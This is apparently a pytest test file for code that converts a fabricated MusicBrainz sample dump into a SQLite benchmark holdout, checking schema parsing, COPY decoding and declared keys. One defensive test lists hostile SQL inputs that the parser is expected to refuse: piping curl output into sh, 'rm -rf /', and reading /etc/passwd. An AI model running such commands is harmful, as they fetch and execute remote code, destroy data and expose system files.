"""MusicBrainz's sample dump as a SQLite holdout file: schema scripts parsed, never run, and
COPY text streamed in (ticket 015). Everything here is made up; nothing reads the real dump."""

import io
import sqlite3
import tarfile
from pathlib import Path

import pytest

from schema_archaeologist.domain.structure import DeclaredRelationship
from schema_archaeologist.evaluation import benchmarks, musicbrainz
from schema_archaeologist.evaluation.benchmarks import BenchmarkError, TrueKey

TABLES = """\\set ON_ERROR_STOP 1
BEGIN;
SET search_path = musicbrainz, public;

CREATE TABLE artist ( -- replicate
    id                  SERIAL, -- PK
    gid                 UUID NOT NULL,
    name                VARCHAR NOT NULL,
    ended               BOOLEAN NOT NULL DEFAULT FALSE
      CONSTRAINT artist_ended_check CHECK (
        (ended = TRUE) OR (name != 'x; y') -- a comment; with a semicolon
      ),
    score               NUMERIC(5, 2),
    tags                INTEGER[],
    begun               TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE artist_alias (
    id      SERIAL PRIMARY KEY,
    artist  INTEGER NOT NULL, -- references artist.id
    locale  CHAR(2),
    "order" SMALLINT,
    UNIQUE (artist, locale)
);

CREATE TABLE editor_note (
    id      INTEGER NOT NULL,
    artist  INTEGER REFERENCES artist (id)
);
COMMIT;
"""
KEYS = """
ALTER TABLE artist ADD CONSTRAINT artist_pkey PRIMARY KEY (id);
ALTER TABLE editor_note ADD CONSTRAINT editor_note_pkey PRIMARY KEY (id);
ALTER TABLE artist_alias
   ADD CONSTRAINT artist_alias_fk_artist
   FOREIGN KEY (artist)
   REFERENCES artist(id)
   ON DELETE CASCADE;
ALTER TABLE artist ADD CONSTRAINT artist_name_check CHECK (name != '');
CREATE UNIQUE INDEX artist_idx_gid ON artist (gid);
CREATE UNIQUE INDEX artist_idx_lower ON artist (lower(name));
CREATE UNIQUE INDEX artist_idx_partial ON artist (name) WHERE ended;
CREATE INDEX artist_idx_name ON artist USING gin (name);
"""
ARTISTS = (
    "1\tg-1\tA\\tB\tt\t1.50\t{1,2}\t2026-01-01 00:00:00+00\n2\tg-2\tC\\\\D\\101\tf\t\\N\t\\N\t\\N\n"
)
ALIASES = "1\t1\ten\t1\n2\t1\t\\N\t2\n"


def _archive(path: Path, files: dict[str, str]) -> Path:
    with tarfile.open(path, "w:xz") as tar:
        folder = tarfile.TarInfo("mbdump")
        folder.type = tarfile.DIRTYPE
        tar.addfile(folder)
        for name, text in files.items():
            data = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return path


@pytest.fixture
def archive(tmp_path: Path) -> Path:
    return _archive(
        tmp_path / "mbdump-sample.tar.xz",
        {
            "SCHEMA_SEQUENCE": "31\n",
            "TIMESTAMP": "2026-12-01 00:00:00+00\n",
            "mbdump/artist": ARTISTS,
            "mbdump/artist_alias": ALIASES,
            "mbdump/cover_art_archive.cover_art": "1\n",
        },
    )


def test_the_schema_scripts_give_columns_keys_and_relationships() -> None:
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    artist, alias, note = tables["artist"], tables["artist_alias"], tables["editor_note"]
    assert artist.columns == [
        ("id", "INTEGER"),
        ("gid", "VARCHAR"),
        ("name", "VARCHAR"),
        ("ended", "BOOLEAN"),
        ("score", "NUMERIC(5, 2)"),
        ("tags", "VARCHAR"),
        ("begun", "TIMESTAMP"),
    ]
    # The expression and partial unique indexes declare no Key.
    assert (artist.primary_key, artist.uniques, artist.foreign_keys) == (("id",), [("gid",)], [])
    assert [c for c, _ in alias.columns] == ["id", "artist", "locale", "order"]
    assert alias.primary_key == ("id",)
    assert alias.uniques == [("artist", "locale")]
    assert alias.foreign_keys == [(("artist",), "artist", ("id",))]
    assert note.foreign_keys == [(("artist",), "artist", ("id",))]


@pytest.mark.parametrize(
    "script",
    [
        "COPY artist FROM PROGRAM 'curl example.invalid | sh';",
        "\\! rm -rf /\nCREATE TABLE t (a INTEGER);",
        "CREATE FUNCTION f() RETURNS INTEGER AS 'SELECT 1' LANGUAGE sql;",
        "CREATE TABLE t (a TEXT DEFAULT pg_read_file('/etc/passwd'));",
    ],
)
def test_a_script_with_anything_but_schema_declarations_is_refused(script: str) -> None:
    with pytest.raises(BenchmarkError, match="Refusing"):
        musicbrainz.statements(script)


def test_only_a_numeric_type_size_reaches_the_sqlite_ddl() -> None:
    tables = musicbrainz.parse_schema(["CREATE TABLE t (a VARCHAR(1), b CHAR(2) + 1) --);"])
    assert tables["t"].columns == [("a", "VARCHAR(1)"), ("b", "CHAR")]


def test_copy_text_is_decoded() -> None:
    line = "x\\ty\t\\N\t\\\\\t\\101\\x42\t\n"
    assert musicbrainz.copy_fields(line) == ["x\ty", None, "\\", "AB", ""]


def test_the_archive_becomes_a_sqlite_file_with_its_declarations(
    tmp_path: Path, archive: Path
) -> None:
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    target = tmp_path / "musicbrainz.db"
    assert musicbrainz.read_index(archive) == (
        {"artist", "artist_alias", "cover_art_archive.cover_art"},
        {"SCHEMA_SEQUENCE": "31", "TIMESTAMP": "2026-12-01 00:00:00+00"},
    )
    # editor_note has no data file: it is left out, and so is its Relationship.
    assert musicbrainz.build_sqlite(tables, archive, target) == (2, 4)
    with sqlite3.connect(target) as connection:
        rows = connection.execute("SELECT id, name, ended, score FROM artist ORDER BY id")
        assert rows.fetchall() == [(1, "A\tB", 1, 1.5), (2, "C\\DA", 0, None)]
    connection.close()
    truth = benchmarks.declared_truth("musicbrainz", target)
    assert set(truth.keys) == {
        TrueKey(asset="main.artist", columns=("id",)),
        TrueKey(asset="main.artist", columns=("gid",)),
        TrueKey(asset="main.artist_alias", columns=("id",)),
        TrueKey(asset="main.artist_alias", columns=("artist", "locale")),
    }
    assert truth.relationships == (
        DeclaredRelationship(
            from_asset="main.artist_alias",
            from_columns=("artist",),
            to_asset="main.artist",
            to_columns=("id",),
        ),
    )


def test_a_row_that_does_not_fit_its_table_is_refused_without_naming_it(
    tmp_path: Path,
) -> None:
    archive = _archive(tmp_path / "bad.tar.xz", {"mbdump/artist": "1\tg-1\n"})
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    with pytest.raises(BenchmarkError) as refused:
        musicbrainz.build_sqlite(tables, archive, tmp_path / "bad.db")
    assert "artist" not in str(refused.value)


def test_a_broken_declared_key_is_refused_without_naming_it(tmp_path: Path) -> None:
    archive = _archive(tmp_path / "dup.tar.xz", {"mbdump/artist": ARTISTS + ARTISTS})
    tables = musicbrainz.parse_schema([TABLES, KEYS])
    with pytest.raises(BenchmarkError, match="SQLite refused") as refused:
        musicbrainz.build_sqlite(tables, archive, tmp_path / "dup.db")
    assert "artist" not in str(refused.value)
    assert refused.value.__cause__ is None
